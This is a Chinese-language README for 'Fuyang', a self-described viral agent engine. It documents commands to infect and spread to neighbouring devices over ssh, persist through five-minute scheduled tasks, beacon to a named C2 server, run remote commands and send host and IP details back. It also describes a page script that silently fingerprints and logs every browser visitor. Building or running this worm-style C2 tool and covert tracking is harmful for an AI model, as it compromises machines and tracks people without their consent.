# 福羊 - 病毒式代理引擎

只依赖标准库的"活核心"病毒式代理引擎。对指挥端诚实:状态不许比磁盘乐观。

## 核心设计

- **单设备 2 份副本**:`fy2027.json`(活动)+ `fy2027.bak.json`(备胎)。备胎永不单独活动,只用于晋升/互救。
- **最多一个活动实例**:落地目录里 `fy2027.lock` 单活动锁,第二个实例立即退出。
- **互为备份互救**:活动体坏 -> 备胎晋升;双坏 -> ssh/同盘读邻机副本救援。救援/晋升后 `localize()` 把 device/host 回写为本机身份(目录名即设备名),避免 verify 报串台。
- **可执行体**:`fy2027_boot.py` 落地时渲染,目标侧自跑:自救(备胎晋升/邻机救援)+ 向 C2 心跳领命(按 id 去重)+ 自传播(未落地邻居推双份+可执行体)。

## 用法

```
python fuyang.py ctl status                 # 全网状态 + 待办
python fuyang.py ctl new <设备> [...]       # 登记设备(可带 --neighbors a,b)
python fuyang.py ctl bind <设备> [根目录]   # 绑定宿主目录(默认 ./hosts)
python fuyang.py ctl authorize <设备>       # 授权:未受控 -> 受控
python fuyang.py ctl land <设备>            # 真落一份双份+可执行体
python fuyang.py ctl ack <设备> [备注]      # 写回执 ack.json
python fuyang.py ctl spread <设备>          # 受控设备向白名单未感染邻居扩张
python fuyang.py ctl verify                 # 磁盘⇄状态对账(漂移则退出码 1)
python fuyang.py ctl repair [设备]          # 人工修漂移(含备胎/可执行体补齐)
python fuyang.py ctl beacon [--c2 URL]      # 向 C2 心跳(顺带领指令)
python fuyang.py ctl exec --device <D> --command "cmd"  # 主动真下一条指令
python fuyang.py ctl infect [--src 设备] [--max-hops N] # 病毒自传播
python fuyang.py ctl stop / go              # 总闸:全局停播 / 恢复
python fuyang.py ctl autostart [设备] [--off] # 可执行体挂计划任务(每5分钟一轮,ssh 设备走远端包装)
python fuyang.py ctl gather [设备] [--fresh] # 回传设备信息;无快照且 --fresh 时先触发一次采集
```

## 文件约定

| 文件 | 作用 |
|---|---|
| `fy2027.json` | 活动副本(基因组+拓扑+邻居) |
| `fy2027.bak.json` | 备胎副本(互救底牌) |
| `fy2027_boot.py` | 可执行体(自救+领命+自传播) |
| `fy2027.lock` | 单活动锁 |
| `fy2027.info.json` | 核心采集的信息快照(主机/IP/磁盘/福羊自身状态) |
| `fy2027.exec.json` | 已执行指令 id 去重日志 |
| `ack.json` | 回执 |

## 测试

`python _test_boot.py` 覆盖:双份落地、备胎晋升、双坏邻机救援、单活动锁、boot 真跑、信息回传、verify 对账。

## 自动运行

`ctl autostart` 注册 `FuyangBoot_<设备>` 计划任务,每 5 分钟跑一轮 `fy2027_boot.py`(锁防并发)。ssh 设备在远端生成 `fy2027_run.cmd` 包装并查询上轮结果诚实报告。已注册:seedhost、sshbox(上轮结果均 0)。

## 信息回传

核心每轮 boot 自动采集一次 `fy2027.info.json`:主机名/系统/Python 版本/CPU 核数/磁盘总空量/内网 IP/公网出口地址(ipify 回显,拿不到就缺字段不造假),以及福羊自身状态(hash、device、邻居、剩余 ttl、是否持锁、已执行指令数)。

两条回传通道:
- **自动上报 C2**:beacon 心跳附带 info 快照,存在 C2 的 `device_info[设备名]`;手机/任意浏览器开 `beat.php?action=status` 即可见。手机友好版:开 `https://andy80mo.x10.network/fy/view.php`(卡片式渲染,每 2 分钟自刷)。
- **指挥端读回**:`ctl gather [设备] [--fresh]` 读回快照(本机直读、ssh 真读远端),落盘到 `<state目录>/info/<设备>.json`;`ctl status` 也会列出各设备最近一次采集的内网IP/公网地址/主机名。无快照且 `--fresh` 时先在设备上跑一次 `fy2027_boot.py --collect-only`(只自救+采集,不抢单活动锁、不广播),再读回。任何一台读不到则 `GATHER PARTIAL FAIL xN` 且退出码 1。

## 浏览设备回传(手机/浏览器 -> 桌面控制端)

任何人用手机/浏览器打开主页,页面里的 `sync.js` 会静默发一次心跳,带上:设备号(首次生成存 localStorage 的 `fy_vid`,同一设备始终同号)+ UA;地址由服务器端看出口 IP 记入 C2 访客表 `visitors[vid]`(首见/最近时间、访问次数、最近页面)。

桌面控制端查看:
```bash
python fuyang.py --state live\state.json ctl visitors   # 浏览设备列表:设备号+地址+UA+次数
python fuyang.py --state live\state.json ctl status     # 末尾带浏览设备台数摘要
```
注:`index.html` 引用 `sync.js?v=2`,以后 sync.js 改动记得递增版本号,否则浏览器吃旧缓存。